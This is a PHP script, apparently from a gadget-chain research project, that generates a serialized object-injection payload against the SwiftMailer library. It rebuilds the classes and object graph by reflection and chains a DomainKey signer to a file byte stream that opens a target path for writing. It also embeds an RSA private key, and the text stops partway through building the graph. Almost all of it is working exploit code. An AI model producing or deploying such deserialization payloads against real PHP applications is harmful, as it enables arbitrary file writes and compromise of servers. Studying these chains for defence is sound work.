<?php
/**
 * PHP deserialization-chain payload generator
 * project: swiftmailer  chain: fw-fw1
 * chain: set -u cd "$(dirname "$0")/../.." target="$PWD/exh/proof/fw-fw1-target.txt" raw="$PWD/exh/evidence/fw-fw1.raw" rm -f "$target"
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-fw1.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class Swift_Message {
    public $headerSigners;
    public $bodySigners;
    public $savedMessage;
    public $userFormat;
    public $userCharset;
    public $userDelSp;
    public $nestingLevel;
    public $headers;
    public $body;
    public $encoder;
    public $idGenerator;
    public $boundary;
    public $compositeRanges;
    public $compoundLevelFilters;
    public $cache;
    public $immediateChildren;
    public $children;
    public $maxLineLength;
    public $alternativePartOrder;
    public $id;
    public $cacheKey;
    public $userContentType;
    public $nestingLevel_2;
}

#[\AllowDynamicProperties]
class Swift_Mime_SimpleHeaderSet {
    public $factory;
    public $headers;
    public $order;
    public $required;
    public $charset;
}

#[\AllowDynamicProperties]
class Swift_Mime_SimpleHeaderFactory {
    public $encoder;
    public $paramEncoder;
    public $emailValidator;
    public $charset;
    public $addressEncoder;
}

#[\AllowDynamicProperties]
class Swift_Mime_HeaderEncoder_QpHeaderEncoder {
    public $charStream;
    public $filter;
}

#[\AllowDynamicProperties]
class Swift_CharacterStream_NgCharacterStream {
    public $charReader;
    public $charReaderFactory;
    public $charset;
    public $datas;
    public $datasSize;
    public $map;
    public $mapType;
    public $charCount;
    public $currentPos;
}

#[\AllowDynamicProperties]
class Swift_CharacterReaderFactory_SimpleCharacterReaderFactory {
}

#[\AllowDynamicProperties]
class Swift_Encoder_Rfc2231Encoder {
    public $charStream;
}

#[\AllowDynamicProperties]
class Swift_AddressEncoder_IdnAddressEncoder {
}

#[\AllowDynamicProperties]
class Swift_Mime_ContentEncoder_PlainContentEncoder {
    public $name;
    public $canonical;
}

#[\AllowDynamicProperties]
class Swift_Mime_IdGenerator {
    public $idRight;
}

#[\AllowDynamicProperties]
class Swift_KeyCache_ArrayKeyCache {
    public $contents;
    public $stream;
}

#[\AllowDynamicProperties]
class Swift_KeyCache_SimpleKeyCacheInputStream {
    public $keyCache;
    public $nsKey;
    public $itemKey;
    public $writeThrough;
}

#[\AllowDynamicProperties]
class Swift_Signers_DomainKeySigner {
    public $privateKey;
    public $domainName;
    public $selector;
    public $hashAlgorithm;
    public $canon;
    public $ignoredHeaders;
    public $signerIdentity;
    public $debugHeaders;
    public $signedHeaders;
    public $domainKeyHeader;
    public $hashHandler;
    public $canonData;
    public $bodyCanonEmptyCounter;
    public $bodyCanonIgnoreStart;
    public $bodyCanonSpace;
    public $bodyCanonLastChar;
    public $bodyCanonLine;
    public $bound;
}

#[\AllowDynamicProperties]
class Swift_ByteStream_FileByteStream {
    public $offset;
    public $path;
    public $mode;
    public $reader;
    public $writer;
    public $seekable;
    public $sequence;
    public $filters;
    public $writeBuffer;
    public $mirrors;
}

#[\AllowDynamicProperties]
class Swift_KeyCache_NullKeyCache {
}
}

namespace Egulias\EmailValidator {
#[\AllowDynamicProperties]
class EmailValidator {
    public $lexer;
    public $warnings;
    public $error;
}

#[\AllowDynamicProperties]
class EmailLexer {
    public $charValue;
    public $hasInvalidTokens;
    public $previous;
    public $token;
    public $lookahead;
    public $accumulator;
    public $hasToRecord;
    public $input;
    public $tokens;
    public $position;
    public $peek;
    public $regex;
}
}

namespace Doctrine\Common\Lexer {
#[\AllowDynamicProperties]
class Token {
    public $value;
    public $type;
    public $position;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Swift_Message'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Swift_Message\x00headerSigners", "\x00Swift_Message\x00bodySigners", "\x00Swift_Message\x00savedMessage", "\x00*\x00userFormat", "\x00*\x00userCharset", "\x00*\x00userDelSp", "\x00Swift_Mime_MimePart\x00nestingLevel", "\x00Swift_Mime_SimpleMimeEntity\x00headers", "\x00Swift_Mime_SimpleMimeEntity\x00body", "\x00Swift_Mime_SimpleMimeEntity\x00encoder", "\x00Swift_Mime_SimpleMimeEntity\x00idGenerator", "\x00Swift_Mime_SimpleMimeEntity\x00boundary", "\x00Swift_Mime_SimpleMimeEntity\x00compositeRanges", "\x00Swift_Mime_SimpleMimeEntity\x00compoundLevelFilters", "\x00Swift_Mime_SimpleMimeEntity\x00cache", "\x00Swift_Mime_SimpleMimeEntity\x00immediateChildren", "\x00Swift_Mime_SimpleMimeEntity\x00children", "\x00Swift_Mime_SimpleMimeEntity\x00maxLineLength", "\x00Swift_Mime_SimpleMimeEntity\x00alternativePartOrder", "\x00Swift_Mime_SimpleMimeEntity\x00id", "\x00Swift_Mime_SimpleMimeEntity\x00cacheKey", "\x00*\x00userContentType", "\x00Swift_Mime_SimpleMimeEntity\x00nestingLevel"];
setp($v1, "headerSigners", []);
setp($v1, "bodySigners", []);
setp($v1, "savedMessage", []);
setp($v1, "userFormat", null);
setp($v1, "userCharset", "utf-8");
setp($v1, "userDelSp", null);
setp($v1, "nestingLevel", 4096);
$v9 = (new \ReflectionClass('Swift_Mime_SimpleHeaderSet'))->newInstanceWithoutConstructor();
$v9->__props = ["\x00Swift_Mime_SimpleHeaderSet\x00factory", "\x00Swift_Mime_SimpleHeaderSet\x00headers", "\x00Swift_Mime_SimpleHeaderSet\x00order", "\x00Swift_Mime_SimpleHeaderSet\x00required", "\x00Swift_Mime_SimpleHeaderSet\x00charset"];
$v10 = (new \ReflectionClass('Swift_Mime_SimpleHeaderFactory'))->newInstanceWithoutConstructor();
$v10->__props = ["\x00Swift_Mime_SimpleHeaderFactory\x00encoder", "\x00Swift_Mime_SimpleHeaderFactory\x00paramEncoder", "\x00Swift_Mime_SimpleHeaderFactory\x00emailValidator", "\x00Swift_Mime_SimpleHeaderFactory\x00charset", "\x00Swift_Mime_SimpleHeaderFactory\x00addressEncoder"];
$v11 = (new \ReflectionClass('Swift_Mime_HeaderEncoder_QpHeaderEncoder'))->newInstanceWithoutConstructor();
$v11->__props = ["\x00*\x00charStream", "\x00*\x00filter"];
$v12 = (new \ReflectionClass('Swift_CharacterStream_NgCharacterStream'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00Swift_CharacterStream_NgCharacterStream\x00charReader", "\x00Swift_CharacterStream_NgCharacterStream\x00charReaderFactory", "\x00Swift_CharacterStream_NgCharacterStream\x00charset", "\x00Swift_CharacterStream_NgCharacterStream\x00datas", "\x00Swift_CharacterStream_NgCharacterStream\x00datasSize", "\x00Swift_CharacterStream_NgCharacterStream\x00map", "\x00Swift_CharacterStream_NgCharacterStream\x00mapType", "\x00Swift_CharacterStream_NgCharacterStream\x00charCount", "\x00Swift_CharacterStream_NgCharacterStream\x00currentPos"];
setp($v12, "charReader", null);
$v14 = (new \ReflectionClass('Swift_CharacterReaderFactory_SimpleCharacterReaderFactory'))->newInstanceWithoutConstructor();
$v14->__props = [];
setp($v12, "charReaderFactory", $v14);
setp($v12, "charset", "utf-8");
setp($v12, "datas", "");
setp($v12, "datasSize", 0);
setp($v12, "map", null);
setp($v12, "mapType", 0);
setp($v12, "charCount", 0);
setp($v12, "currentPos", 0);
setp($v11, "charStream", $v12);
setp($v11, "filter", null);
setp($v10, "encoder", $v11);
$v23 = (new \ReflectionClass('Swift_Encoder_Rfc2231Encoder'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00Swift_Encoder_Rfc2231Encoder\x00charStream"];
$v24 = (new \ReflectionClass('Swift_CharacterStream_NgCharacterStream'))->newInstanceWithoutConstructor();
$v24->__props = ["\x00Swift_CharacterStream_NgCharacterStream\x00charReader", "\x00Swift_CharacterStream_NgCharacterStream\x00charReaderFactory", "\x00Swift_CharacterStream_NgCharacterStream\x00charset", "\x00Swift_CharacterStream_NgCharacterStream\x00datas", "\x00Swift_CharacterStream_NgCharacterStream\x00datasSize", "\x00Swift_CharacterStream_NgCharacterStream\x00map", "\x00Swift_CharacterStream_NgCharacterStream\x00mapType", "\x00Swift_CharacterStream_NgCharacterStream\x00charCount", "\x00Swift_CharacterStream_NgCharacterStream\x00currentPos"];
setp($v24, "charReader", null);
setp($v24, "charReaderFactory", $v14);
setp($v24, "charset", "utf-8");
setp($v24, "datas", "");
setp($v24, "datasSize", 0);
setp($v24, "map", null);
setp($v24, "mapType", 0);
setp($v24, "charCount", 0);
setp($v24, "currentPos", 0);
setp($v23, "charStream", $v24);
setp($v10, "paramEncoder", $v23);
$v34 = (new \ReflectionClass('Egulias\\EmailValidator\\EmailValidator'))->newInstanceWithoutConstructor();
$v34->__props = ["\x00Egulias\\EmailValidator\\EmailValidator\x00lexer", "\x00Egulias\\EmailValidator\\EmailValidator\x00warnings", "\x00Egulias\\EmailValidator\\EmailValidator\x00error"];
$v35 = (new \ReflectionClass('Egulias\\EmailValidator\\EmailLexer'))->newInstanceWithoutConstructor();
$v35->__props = ["\x00*\x00charValue", "\x00*\x00hasInvalidTokens", "\x00*\x00previous", "token", "lookahead", "\x00Egulias\\EmailValidator\\EmailLexer\x00accumulator", "\x00Egulias\\EmailValidator\\EmailLexer\x00hasToRecord", "\x00Doctrine\\Common\\Lexer\\AbstractLexer\x00input", "\x00Doctrine\\Common\\Lexer\\AbstractLexer\x00tokens", "\x00Doctrine\\Common\\Lexer\\AbstractLexer\x00position", "\x00Doctrine\\Common\\Lexer\\AbstractLexer\x00peek", "\x00Doctrine\\Common\\Lexer\\AbstractLexer\x00regex"];
setp($v35, "charValue", ["{" => 123, "}" => 125, "(" => 40, ")" => 41, "<" => 60, ">" => 62, "[" => 91, "]" => 93, ":" => 58, ";" => 59, "@" => 64, "\\" => 92, "/" => 47, "," => 44, "." => 46, "'" => 39, "`" => 96, "\"" => 34, "-" => 45, "::" => 5858, " " => 32, "\x09" => 9, "\x0D" => 13, "\x0A" => 10, "\x0D\x0A" => 1310, "IPv6" => 301, "" => null, "\\0" => 0, "*" => 42, "!" => 33, "&" => 38, "^" => 94, "\$" => 36, "%" => 37, "~" => 126, "|" => 124, "_" => 95, "=" => 61, "+" => 43, "\xC2\xBF" => 168, "?" => 63, "#" => 35, "\xC2\xA1" => 173]);
setp($v35, "hasInvalidTokens", false);
setp($v35, "previous", ["value" => "generated", "type" => 300, "position" => 39]);
setp($v35, "token", ["value" => "", "type" => null, "position" => 0]);
setp($v35, "lookahead", null);
setp($v35, "accumulator", "swift.generated");
setp($v35, "hasToRecord", false);
setp($v35, "input", "d31e0964baaf9bb6f7857231fa1f93bd@swift.generated");
$v94 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v94->__props = ["value", "type", "position"];
setp($v94, "value", "d");
setp($v94, "type", 300);
setp($v94, "position", 0);
$v98 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v98->__props = ["value", "type", "position"];
setp($v98, "value", "31");
setp($v98, "type", 300);
setp($v98, "position", 1);
$v102 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v102->__props = ["value", "type", "position"];
setp($v102, "value", "e");
setp($v102, "type", 300);
setp($v102, "position", 3);
$v106 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v106->__props = ["value", "type", "position"];
setp($v106, "value", "0964");
setp($v106, "type", 300);
setp($v106, "position", 4);
$v110 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v110->__props = ["value", "type", "position"];
setp($v110, "value", "baaf");
setp($v110, "type", 300);
setp($v110, "position", 8);
$v114 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v114->__props = ["value", "type", "position"];
setp($v114, "value", "9");
setp($v114, "type", 300);
setp($v114, "position", 12);
$v118 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v118->__props = ["value", "type", "position"];
setp($v118, "value", "bb6");
setp($v118, "type", 300);
setp($v118, "position", 13);
$v122 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v122->__props = ["value", "type", "position"];
setp($v122, "value", "f");
setp($v122, "type", 300);
setp($v122, "position", 16);
$v126 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v126->__props = ["value", "type", "position"];
setp($v126, "value", "7857231");
setp($v126, "type", 300);
setp($v126, "position", 17);
$v130 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v130->__props = ["value", "type", "position"];
setp($v130, "value", "fa");
setp($v130, "type", 300);
setp($v130, "position", 24);
$v134 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v134->__props = ["value", "type", "position"];
setp($v134, "value", "1");
setp($v134, "type", 300);
setp($v134, "position", 26);
$v138 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v138->__props = ["value", "type", "position"];
setp($v138, "value", "f");
setp($v138, "type", 300);
setp($v138, "position", 27);
$v142 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v142->__props = ["value", "type", "position"];
setp($v142, "value", "93");
setp($v142, "type", 300);
setp($v142, "position", 28);
$v146 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v146->__props = ["value", "type", "position"];
setp($v146, "value", "bd");
setp($v146, "type", 300);
setp($v146, "position", 30);
$v150 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v150->__props = ["value", "type", "position"];
setp($v150, "value", "@");
setp($v150, "type", 64);
setp($v150, "position", 32);
$v154 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v154->__props = ["value", "type", "position"];
setp($v154, "value", "swift");
setp($v154, "type", 300);
setp($v154, "position", 33);
$v158 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v158->__props = ["value", "type", "position"];
setp($v158, "value", ".");
setp($v158, "type", 46);
setp($v158, "position", 38);
$v162 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v162->__props = ["value", "type", "position"];
setp($v162, "value", "generated");
setp($v162, "type", 300);
setp($v162, "position", 39);
setp($v35, "tokens", [0 => $v94, 1 => $v98, 2 => $v102, 3 => $v106, 4 => $v110, 5 => $v114, 6 => $v118, 7 => $v122, 8 => $v126, 9 => $v130, 10 => $v134, 11 => $v138, 12 => $v142, 13 => $v146, 14 => $v150, 15 => $v154, 16 => $v158, 17 => $v162]);
setp($v35, "position", 18);
setp($v35, "peek", 0);
setp($v35, "regex", "/([a-zA-Z]+[46]?)|([^\\x00-\\x7F])|([0-9]+)|(\\r\\n)|(::)|(\\s+?)|(.)|[\\xA0-\\xff]+/iu");
setp($v34, "lexer", $v35);
setp($v34, "warnings", []);
setp($v34, "error", null);
setp($v10, "emailValidator", $v34);
setp($v10, "charset", "utf-8");
$v172 = (new \ReflectionClass('Swift_AddressEncoder_IdnAddressEncoder'))->newInstanceWithoutConstructor();
$v172->__props = [];
setp($v10, "addressEncoder", $v172);
setp($v9, "factory", $v10);
setp($v9, "headers", []);
setp($v9, "order", []);
setp($v9, "required", []);
setp($v9, "charset", "utf-8");
setp($v1, "headers", $v9);
setp($v1, "body", null);
$v178 = (new \ReflectionClass('Swift_Mime_ContentEncoder_PlainContentEncoder'))->newInstanceWithoutConstructor();
$v178->__props = ["\x00Swift_Mime_ContentEncoder_PlainContentEncoder\x00name", "\x00Swift_Mime_ContentEncoder_PlainContentEncoder\x00canonical"];
setp($v178, "name", "7bit");
setp($v178, "canonical", true);
setp($v1, "encoder", $v178);
$v181 = (new \ReflectionClass('Swift_Mime_IdGenerator'))->newInstanceWithoutConstructor();
$v181->__props = ["\x00Swift_Mime_IdGenerator\x00idRight"];
setp($v181, "idRight", "swift.generated");
setp($v1, "idGenerator", $v181);
setp($v1, "boundary", null);
setp($v1, "compositeRanges", ["multipart/mixed" => [0 => 16, 1 => 256], "multipart/alternative" => [0 => 256, 1 => 4096], "multipart/related" => [0 => 4096, 1 => 65536]]);
setp($v1, "compoundLevelFilters", [69632 => [4096 => ["text/plain" => 4096, "text/html" => 65536]]]);
$v199 = (new \ReflectionClass('Swift_KeyCache_ArrayKeyCache'))->newInstanceWithoutConstructor();
$v199->__props = ["\x00Swift_KeyCache_ArrayKeyCache\x00contents", "\x00Swift_KeyCache_ArrayKeyCache\x00stream"];
$v200 = (new \ReflectionClass('Doctrine\\Common\\Lexer\\Token'))->newInstanceWithoutConstructor();
$v200->__props = ["value", "type", "position"];
setp($v200, "value", "x");
setp($v200, "type", "t");
setp($v200, "position", 0);
setp($v199, "contents", $v200);
$v204 = (new \ReflectionClass('Swift_KeyCache_SimpleKeyCacheInputStream'))->newInstanceWithoutConstructor();
$v204->__props = ["\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00keyCache", "\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00nsKey", "\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00itemKey", "\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00writeThrough"];
setp($v204, "keyCache", null);
setp($v204, "nsKey", null);
setp($v204, "itemKey", null);
setp($v204, "writeThrough", null);
setp($v199, "stream", $v204);
setp($v1, "cache", $v199);
setp($v1, "immediateChildren", []);
setp($v1, "children", []);
setp($v1, "maxLineLength", 78);
setp($v1, "alternativePartOrder", ["text/plain" => 1, "text/html" => 2, "multipart/related" => 3]);
setp($v1, "id", "d31e0964baaf9bb6f7857231fa1f93bd@swift.generated");
$v217 = (new \ReflectionClass('Swift_Message'))->newInstanceWithoutConstructor();
$v217->__props = ["\x00Swift_Message\x00headerSigners", "\x00Swift_Message\x00bodySigners", "\x00Swift_Message\x00savedMessage", "\x00*\x00userFormat", "\x00*\x00userCharset", "\x00*\x00userDelSp", "\x00Swift_Mime_MimePart\x00nestingLevel", "\x00Swift_Mime_SimpleMimeEntity\x00headers", "\x00Swift_Mime_SimpleMimeEntity\x00body", "\x00Swift_Mime_SimpleMimeEntity\x00encoder", "\x00Swift_Mime_SimpleMimeEntity\x00idGenerator", "\x00Swift_Mime_SimpleMimeEntity\x00boundary", "\x00Swift_Mime_SimpleMimeEntity\x00compositeRanges", "\x00Swift_Mime_SimpleMimeEntity\x00compoundLevelFilters", "\x00Swift_Mime_SimpleMimeEntity\x00cache", "\x00Swift_Mime_SimpleMimeEntity\x00immediateChildren", "\x00Swift_Mime_SimpleMimeEntity\x00children", "\x00Swift_Mime_SimpleMimeEntity\x00maxLineLength", "\x00Swift_Mime_SimpleMimeEntity\x00alternativePartOrder", "\x00Swift_Mime_SimpleMimeEntity\x00id", "\x00Swift_Mime_SimpleMimeEntity\x00cacheKey", "\x00*\x00userContentType", "\x00Swift_Mime_SimpleMimeEntity\x00nestingLevel"];
$v219 = (new \ReflectionClass('Swift_Signers_DomainKeySigner'))->newInstanceWithoutConstructor();
$v219->__props = ["\x00*\x00privateKey", "\x00*\x00domainName", "\x00*\x00selector", "\x00*\x00hashAlgorithm", "\x00*\x00canon", "\x00*\x00ignoredHeaders", "\x00*\x00signerIdentity", "\x00*\x00debugHeaders", "\x00Swift_Signers_DomainKeySigner\x00signedHeaders", "\x00*\x00domainKeyHeader", "\x00Swift_Signers_DomainKeySigner\x00hashHandler", "\x00Swift_Signers_DomainKeySigner\x00canonData", "\x00Swift_Signers_DomainKeySigner\x00bodyCanonEmptyCounter", "\x00Swift_Signers_DomainKeySigner\x00bodyCanonIgnoreStart", "\x00Swift_Signers_DomainKeySigner\x00bodyCanonSpace", "\x00Swift_Signers_DomainKeySigner\x00bodyCanonLastChar", "\x00Swift_Signers_DomainKeySigner\x00bodyCanonLine", "\x00Swift_Signers_DomainKeySigner\x00bound"];
setp($v219, "privateKey", "-----BEGIN RSA PRIVATE KEY-----\x0AMIICXQIBAAKBgQDRpx277bhMnUSga718Dd7P7ZA+23B8kBzqie3hFklaPFL8R18w\x0AbVjHU4VHJq1SIrkbaX9MKnuAl4y9VSruQuJtjb9k1mk1CaWgESwK0ViOx9ugoI4B\x0AcmEToyO/gCPKAkF69r7Lfy/M0VOxXH58QURCQU3dS3pm5SP8hhy/ag8fowIDAQAB\x0AAoGATbKBcoRHKR2fsVQ8hR0e1jBUpPbuWTuPe9xiLGj2BlsU5ioNPQVJQZXSbuwG\x0Aj8oOj/opEzErVBzWK9TEdEiVYRhcyPc6awiIulZAp928TRsP0+ZjKOTXtgU40GNf\x0ABqdaI8oMgSjeB3mbJP9S9ghVmOEN1AArOPBrWKyIEcDq/gECQQD5C0rb1lYqN7Om\x0Ayx6gYUXW91xs40PCtNI1EVtFVkVb4B3Dsz3tmi93NxgDK+fJLcid3Yx4PF0v1pm6\x0AysBU2vupAkEA14IrToWxTtzcPI9852TJ4A9IA93Y7AppmWzkxp0uPM0tmRIuOpK+\x0AfoLPtdLcXE7KAtHoHnccpGSQE33clb5wawJBAOYPHXcZd/2F+UqCZudnFHoxhcr8\x0A4nKyUWE+iF70BByMW1KWeQXOIjzxwxfi7jq1NZdHu2Sy9q6jgt3AQI3iwQkCQCy0\x0AgP1R+H0OjdU2QsfRfZswMFU1ARm98zfzgeW9l2jfezUEs3hNFp0xz5q9Oh8f7QH2\x0AvzsKpHNptQWGF2sszS8CQQCMZbkmUguZhj72vvJ33bbugLtjv2AjTQxwAOAZZF+3\x0A6P1HpTADFnZQZbGAmjJNT//JEHs6+TTbb1Wjj+mJHbmR\x0A-----END RSA PRIVATE KEY-----\x0A");
setp($v219, "domainName", "example.com");
setp($v219, "selector", "sel");
setp($v219, "hashAlgorithm", "rsa-sha1");
setp($v219, "canon", "simple");
setp($v219, "ignoredHeaders", []);
setp($v219, "signerIdentity", "@example.com");
setp($v219, "debugHeaders", false);
setp($v219, "signedHeaders", []);
setp($v219, "domainKeyHeader", null);
setp($v219, "hashHandler", null);
setp($v219, "canonData", "");
setp($v219, "bodyCanonEmptyCounter", 0);
setp($v219, "bodyCanonIgnoreStart", 2);
setp($v219, "bodyCanonSpace", false);
setp($v219, "bodyCanonLastChar", null);
setp($v219, "bodyCanonLine", "");
$v238 = (new \ReflectionClass('Swift_ByteStream_FileByteStream'))->newInstanceWithoutConstructor();
$v238->__props = ["\x00Swift_ByteStream_FileByteStream\x00offset", "\x00Swift_ByteStream_FileByteStream\x00path", "\x00Swift_ByteStream_FileByteStream\x00mode", "\x00Swift_ByteStream_FileByteStream\x00reader", "\x00Swift_ByteStream_FileByteStream\x00writer", "\x00Swift_ByteStream_FileByteStream\x00seekable", "\x00*\x00sequence", "\x00Swift_ByteStream_AbstractFilterableInputStream\x00filters", "\x00Swift_ByteStream_AbstractFilterableInputStream\x00writeBuffer", "\x00Swift_ByteStream_AbstractFilterableInputStream\x00mirrors"];
setp($v238, "offset", 0);
setp($v238, "path", "/data/phpggc-hunt/projects/swiftmailer/exh/proof/fw-fw1-target.txt");
setp($v238, "mode", "w+b");
setp($v238, "reader", null);
setp($v238, "writer", null);
setp($v238, "seekable", null);
setp($v238, "sequence", 0);
setp($v238, "filters", []);
setp($v238, "writeBuffer", "");
setp($v238, "mirrors", []);
setp($v219, "bound", [0 => $v238]);
setp($v217, "headerSigners", [0 => $v219]);
setp($v217, "bodySigners", []);
setp($v217, "savedMessage", []);
setp($v217, "userFormat", null);
setp($v217, "userCharset", "utf-8");
setp($v217, "userDelSp", null);
setp($v217, "nestingLevel", 4096);
$v255 = (new \ReflectionClass('Swift_Mime_SimpleHeaderSet'))->newInstanceWithoutConstructor();
$v255->__props = ["\x00Swift_Mime_SimpleHeaderSet\x00factory", "\x00Swift_Mime_SimpleHeaderSet\x00headers", "\x00Swift_Mime_SimpleHeaderSet\x00order", "\x00Swift_Mime_SimpleHeaderSet\x00required", "\x00Swift_Mime_SimpleHeaderSet\x00charset"];
$v256 = (new \ReflectionClass('Swift_Mime_SimpleHeaderFactory'))->newInstanceWithoutConstructor();
$v256->__props = ["\x00Swift_Mime_SimpleHeaderFactory\x00encoder", "\x00Swift_Mime_SimpleHeaderFactory\x00paramEncoder", "\x00Swift_Mime_SimpleHeaderFactory\x00emailValidator", "\x00Swift_Mime_SimpleHeaderFactory\x00charset", "\x00Swift_Mime_SimpleHeaderFactory\x00addressEncoder"];
$v257 = (new \ReflectionClass('Swift_Mime_HeaderEncoder_QpHeaderEncoder'))->newInstanceWithoutConstructor();
$v257->__props = ["\x00*\x00charStream", "\x00*\x00filter"];
$v258 = (new \ReflectionClass('Swift_CharacterStream_NgCharacterStream'))->newInstanceWithoutConstructor();
$v258->__props = ["\x00Swift_CharacterStream_NgCharacterStream\x00charReader", "\x00Swift_CharacterStream_NgCharacterStream\x00charReaderFactory", "\x00Swift_CharacterStream_NgCharacterStream\x00charset", "\x00Swift_CharacterStream_NgCharacterStream\x00datas", "\x00Swift_CharacterStream_NgCharacterStream\x00datasSize", "\x00Swift_CharacterStream_NgCharacterStream\x00map", "\x00Swift_CharacterStream_NgCharacterStream\x00mapType", "\x00Swift_CharacterStream_NgCharacterStream\x00charCount", "\x00Swift_CharacterStream_NgCharacterStream\x00currentPos"];
setp($v258, "charReader", null);
setp($v258, "charReaderFactory", $v14);
